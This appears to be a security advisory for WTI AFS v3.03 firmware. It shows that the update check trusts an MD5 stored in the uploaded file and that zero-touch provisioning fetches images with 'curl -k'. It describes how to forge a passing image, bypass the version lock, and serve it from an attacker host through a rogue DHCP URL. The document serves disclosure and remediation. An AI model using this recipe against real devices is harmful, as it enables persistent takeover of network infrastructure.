# WTI AFS v3.03 (wti3352_afs, ARM) — Firmware update chain has no signature verification; ZTP fetches firmware and configuration with `curl -k`

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-494 (Download of Code Without Integrity Check), CWE-295 (Improper Certificate Validation) |
| CVSS 3.1 | 7.5 `CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `uimage_3352_128512_afs_v3.03.img` (AFS v3.03, U-Boot image name `wti3352_afs`) |
| SHA-256 | `c2f1d84e8f9e1141c05445f8bd788eeb0bae2fef75426d694702363120f84dd5` |
| Vendor | WTI (Western Telematic, Inc.) |
| Firmware ID | B12-30 |
| Report date | 2026-12-28 |

## Summary

The WTI AFS v3.03 update chain accepts any image an attacker can place in its staging directory. The only
check, `/bin/brmd5`, compares an MD5 digest that is stored inside the uploaded file itself, plus a unit-type
tag and a version tag that are also taken from that file; there is no public key and no signature anywhere in
the chain. The zero-touch-provisioning (ZTP) path additionally downloads both the firmware image and the whole
device configuration from a DHCP-supplied URL with `curl -k`, so TLS certificate validation is disabled. An
adjacent-network attacker running a rogue DHCP server (or intercepting the provisioning traffic) can therefore
feed a device its own firmware and its own administrator configuration without any credential; the image is
written to NAND flash by a root cron job and booted after reboot, giving persistent code execution.

## Vulnerability Details

The image is a U-Boot legacy uImage (magic `0x27051956`, type 4, gzip). After the 64-byte header there is one
gzip stream holding three concatenated parts: `zImage` (file offset `0x50`), an ext2 ramdisk (`0x5c3ac0`,
268,435,456 bytes uncompressed) and a 65,383-byte FDT (`0x2648358`). All offsets below are virtual addresses
of the ELF binaries in that ramdisk; in both `/bin/brmd5` and `/bin/server` vaddr = file offset + 0x8000.

### 1. The only "verification" is an MD5 taken from the uploaded file

`/bin/brmd5` (13,904 bytes, ARM EABI, glibc 2.16, `.text` 0x8768) parses the uploaded file as a payload
followed by seven fixed 16-byte trailers, read from the end of the file:

| Trailer (from end of file) | Content | Code |
|---|---|---|
| 1 (last 16 bytes) | unit-type tag, also written to `/tmp/unittypeextract.txt` | 0x8e0c–0x8e6c |
| 2 | MD5 digest | 0x8e70–0x8e9c |
| 3–7 | `flash8bit`, `flashformat`, version, version-lock, `uartintel` tags | 0x8ea0–0x8f40 |

The digest is read from the file that is being checked and then cut off with `ftruncate()`:

![image](image/1.png)

`brmd5` then computes the MD5 of the remaining bytes (own implementation, 0x90c0–0x9114) and compares it
with the 16 bytes it just read from the file:

![image](image/2.png)

The remaining checks are equally attacker-controlled:

* unit type: `strstr(contents of /etc/WTI.unit, unit-type tag)` (0x8f98–0x8fa8) — any line of `/etc/WTI.unit`
  copied into the trailer passes;
* flash tags: `strstr(/etc/WTI.unit, "FLASH8BIT*******" / "FLASHW5R0*******" / "UARTINTEL*******")`
  (0x8fb0–0x9004, 0x9040–0x9068);
* version lock: skipped when the version trailer is the vendor's wildcard `vX.XX***********`
  (`.rodata` 0xa2ac, checked at 0x9080–0x9098; the debug build `/bin/brmd5_dbg` prints
  "version lock bypass enabled by development version tag") or when `/tmp/versionBYPASS.txt` exists
  (`access()` in `main`, 0x8774–0x878c; `/tmp` is `chmod 0777`).

Result: `touch /tmp/parseOK.txt` or `touch /tmp/parseFAIL.txt` (0x87b4–0x87c0). Nothing in `brmd5` or
`/bin/server` references a key, a signature format or a signature API; the OpenSSL calls in `server` are
certificate handling for VPN/Web/SSH.

### 2. Every entry point ends in the same unchecked flash write

* **ZTP (`DoZTP`)**: the URL comes from DHCP (`wtinetwork.config-url`, `wtinetwork.firmware-url`,
  `bootfile-name`; strings at 0x44b733, 0x44b85b, 0x44bb24). `DoZTP` builds
  `curl %s --output /tmp/ramdisk1/name.binary --verbose --retry 5 --retry-delay 5 --connect-timeout 30 -s -f -k`
  (format string 0x44bf64) and runs it with `system()`; the configuration side downloads `/tmp/config.xml` the
  same way and installs it with `cp -arf /tmp/config.xml /flash/wti_config.xml` (0x44be74).

![image](image/3.png)

  `DoZTP` then calls `/bin/brmd5 /tmp/ramdisk1/name.binary` (0x338514), renames the file to
  `image.binary1` (0x338578) and calls `Writefirmdotsh(0)` (0x3386c8).
* **Incremental upgrade**: `construct_get_update_file` calls the same `brmd5` command (0x145eb0).
* **Manual "Upload Firmware (MD5 Image File)"**: the server creates `/tmp/uf_mode_md5_firmware_flag_dir`
  and starts FTP/SFTP/TFTP. The WTI-modified upload daemons run the check themselves once the flag directory
  exists — `/bin/vsftpd` (`/bin/brmd5 /tmp/ramdisk1/%s`, then `mv … image.binary1`), `/bin/sftp-server`
  (same with a fixed name) and `/bin/tftpd-hpa` (`access()`/`system()` pairs at 0xb4a4–0xb5e8, logging
  "WTI-1 /bin/brmd5 … FAILED" when `/tmp/parseOK.txt` is missing). The TFTP service is unauthenticated:
  the generated xinetd stanza (0x44b220) is `user = root`, `server = /bin/tftpd`, `server_args = -c %s`
  serving the `0777` staging directory `/tmp/ramdisk1`.
* **Flash write**: `Writefirmdotsh` (0x326ee0) opens `/etc/firm.sh` with `O_RDWR|O_CREAT|O_TRUNC`, mode
  `0777` (0x326f00–0x326f10) and writes the flash script; `/etc/crontab` contains
  `* * * * * root /etc/firm.sh`. The script's only sanity test is that some line of `/etc/WTI.unit` occurs in
  `/tmp/unittypeextract.txt` — a file `brmd5` wrote from the image's own trailer — and then it runs
  `flash_erase /dev/mtd8 0 0`, `nandwrite -q -b 1 -m /dev/mtd8 -p /tmp/ramdisk1/image.binary1`,
  `fw_setenv bootcmd "nand read 90000000 …; bootm 0x90000000"` and `init 6`. U-Boot `bootm` checks only the
  image's own CRC32 (the U-Boot binary is not part of this image, so its configuration was not reviewed).

## Proof of Concept

`poc/mkimage.py` builds the forged "MD5 image" offline (no device or network contact). The payload is a
structurally valid uImage (correct header and data CRC32, name `evil-backdoor`) whose body is the text
`ATTACKER-CONTROLLED PAYLOAD (not a WTI firmware)` followed by filler; the trailers are appended as
`UARTINTEL*******`, `v0.00`, `vX.XX***********`, `FLASHW5R0*******`, `FLASH8BIT*******`, the MD5 of everything
before it, and finally the unit-type line `RSM8R4********1A` copied from `/etc/WTI.unit`.

On a lab device in factory state, a DHCP server on the provisioning network that returns
`wtinetwork.firmware-url = https://<attacker-host>/evil.bin.md5` makes the device download the file with
`curl -k`, pass it through `brmd5`, rename it to `image.binary1`, generate `/etc/firm.sh` and reboot into it
within about a minute. The same file can be uploaded through the admin-initiated upload window (FTP/SFTP with
any valid account, or TFTP from any adjacent host). The emulated run below shows every step of that chain
with the vendor's own binaries.

## Emulation Verification

* **Level**: full-system QEMU. `qemu-system-arm -M virt,highmem=off -cpu cortex-a15 -m 512` with the Debian
  `vmlinuz-6.1.0-50-armmp` kernel and an initramfs that the IotAgentQemu harness builds from the vendor ext2
  ramdisk (armel, glibc 2.16). The exact QEMU argv is recorded at the top of `poc/emulation_transcript.txt`.
* **Driver**: `cd ~/IotAgentQemu && ~/.conda/envs/iotverify/bin/python poc/drive.py <rootfs> /tmp/b12_30_emu
  <forge_dir> <out.json>` (commands go over the serial console; raw capture in `poc/emu_all.json`).
* **Observed** (guest is the vendor rootfs; `/bin/brmd5`, `/bin/curl` and `/bin/server` are unmodified):

| Guest step | Result |
|---|---|
| `/bin/brmd5 /tmp/ramdisk1/name.binary` on the forged image | `rc=0`, `/tmp/parseOK.txt` created, `/tmp/parseFAIL.txt` absent |
| same on a copy with one MD5 byte flipped | `rc=1`, `/tmp/parseFAIL.txt` |
| same on a copy whose version trailer is `v3.03` | `rc=93` (version lock), `/tmp/parseFAIL.txt` |
| `DoZTP`'s exact `curl … -k` command against an HTTPS server with a self-signed certificate for another name | `rc=0`, "SSL certificate verify result: self-signed certificate (18), continuing anyway", HTTP 200, 262,369 bytes; `brmd5` on the downloaded file `rc=0` |
| the same `curl` without `-k` | `rc=60` (certificate verification failed) |
| `curl -k … config.xml` then `cp -arf /tmp/config.xml /flash/wti_config.xml` | attacker XML installed as the device configuration |
| `LD_PRELOAD=poc/wfd.so /bin/server` (constructor calls `Writefirmdotsh(0)`) | `/etc/firm.sh` grows from the 13-byte stub to 1,820 bytes containing the `nandwrite` of `image.binary1`, `fw_setenv bootcmd` and `init 6`; `/etc/crontab` runs it every minute as root |

![image](image/4_emulation.png)

![image](image/5_emulation.png)

* **Deviations from the device** (all needed only to make the vendor code run in the harness):
  1. `7z` extracts the ext2 ramdisk without symlinks; the 293 symlinks whose targets exist were recreated.
  2. The vendor loader `ld-2.16.so` has only `/usr/local/lib` as built-in search path and looks for
     `/usr/local/etc/ld.so.cache`, which the image does not contain, so `LD_LIBRARY_PATH=/lib:/usr/lib` was
     passed on the kernel command line (the kernel hands it to `init` as environment).
  3. `brmd5` opens `/etc/WTI.unit` with `O_RDWR`; a copy was bind-mounted writable over it. `/etc` was
     remounted writable (the device boots `root=/dev/ram0 rw`) and `/flash` was replaced by a tmpfs for the
     configuration install.
  4. `Writefirmdotsh` was reached through a freestanding `LD_PRELOAD` constructor (`poc/wfd.c`) that stores 1
     in the global at 0x4766ce — the value `main()` stores at server+0x2a257c — and then calls
     `Writefirmdotsh(0)`; the `server` main loop was not started.
* **Not exercised**: the MTD write itself (the guest has no `/dev/mtd8`), `DoZTP` as a function (its shell
  commands were run verbatim), the web/CLI menu and the TFTP service (the harness reports `BootFail`, no
  listener on port 80, because `lt-httpd` does not start without the device configuration).

## Verification notes

Re-unpacked the image (SHA-256 matches the queue entry), re-disassembled `/bin/brmd5`, `/bin/server`,
`/bin/tftpd-hpa` with `llvm-objdump`, and re-read the strings. Differences from
`analysis_batch_12/runs/B12-30/report.md`:

1. **Address mapping**: the report states that in `/bin/server` vaddr equals file offset. It does not:
   vaddr = file offset + 0x8000 (e.g. the `curl -k` format string is file offset 0x443f64, vaddr 0x44bf64).
2. **`brmd5` trailer order**: the report says the last 16 bytes are the MD5 digest. They are the unit-type
   tag; the MD5 is the 16 bytes before it and covers everything preceding it. Confirmed by emulation
   (`/tmp/unittypeextract.txt` = `RSM8R4********1A`, file shrinks by 32 bytes).
3. **Manual upload path**: the report says this path "never invokes brmd5". The WTI-modified `vsftpd`,
   `sftp-server` and `tftpd-hpa` do invoke it when `/tmp/uf_mode_md5_firmware_flag_dir` exists. Which TFTP
   implementation `/bin/tftpd` points to during the upload window was not determined (the image ships the
   link to `tftpd-iputils`; `server` switches it between `tftpd-iputils` and `busybox`).
4. **Version lock**: with the shipped `/etc/WTI.unit` ("TSM Version 6.59") the comparison can never pass
   (emulated `rc=93`); only the wildcard trailer or `/tmp/versionBYPASS.txt` get an image through.
5. **Generated flash script**: it contains the NAND commands (`flash_erase`, `nandwrite`). The NOR strings
   (`eraseall /dev/mtd0`, `cp … /dev/mtd0`, `.rodata` 0x445d0c) are copied into a buffer at 0x3275a0–0x3275b8
   but never written, so they do not appear in `/etc/firm.sh`.
6. `/etc/firm.sh` in the image is a 13-byte stub; it is generated at run time.

Not verified: real hardware, default credentials, the exact conditions under which `DoZTP` starts, the length
of the TFTP upload window.

## Impact

An attacker who can answer DHCP on the provisioning network, intercept the provisioning download, or reach
the unauthenticated TFTP service during an upload window can install arbitrary firmware. The image is written
to flash and booted, so the implant survives reboot and runs with full control of the device (and of every
serial/network port it manages); the same path installs an attacker-chosen configuration, including
administrator credentials. A malformed image bricks the unit. `AC:H` reflects that the ZTP path needs the
device to be in its factory state or ZTP-enabled, and the manual path needs an administrator to have opened
the upload window.

## Suggested Remediation

1. Sign firmware images with an offline key (Ed25519 or RSA-PSS) and verify the signature in `brmd5`/`server`
   before the image is staged, and again in the boot chain (U-Boot verified boot); verify the exact bytes that
   are written to flash. Remove the wildcard version trailer and the `/tmp/versionBYPASS.txt` bypass.
2. ZTP: remove `-k`, validate the provisioning server certificate against a pinned CA, and require the
   configuration file to be signed; do not treat a DHCP-supplied URL as trusted.
3. Harden the staging path: no `0777` on `/tmp` and `/tmp/ramdisk1`, `/etc/firm.sh` not world-writable, no
   unauthenticated TFTP upload (`-c` as root), and an authenticated, integrity-protected transport for manual
   uploads.

## References

- Firmware URL: https://ftp.wti.com/pub/TechSupport/Firmware_ARM/AFS/v3.03/uimage_3352_128512_afs_v3.03.md5
- Firmware ID: B12-30
- Files in this report: `poc/mkimage.py` (forged-image builder), `poc/wfd.c` (WriteFirmdotsh shim),
  `poc/drive.py` (emulation driver), `poc/emulation_transcript.txt`, `poc/emu_all.json` (raw capture)
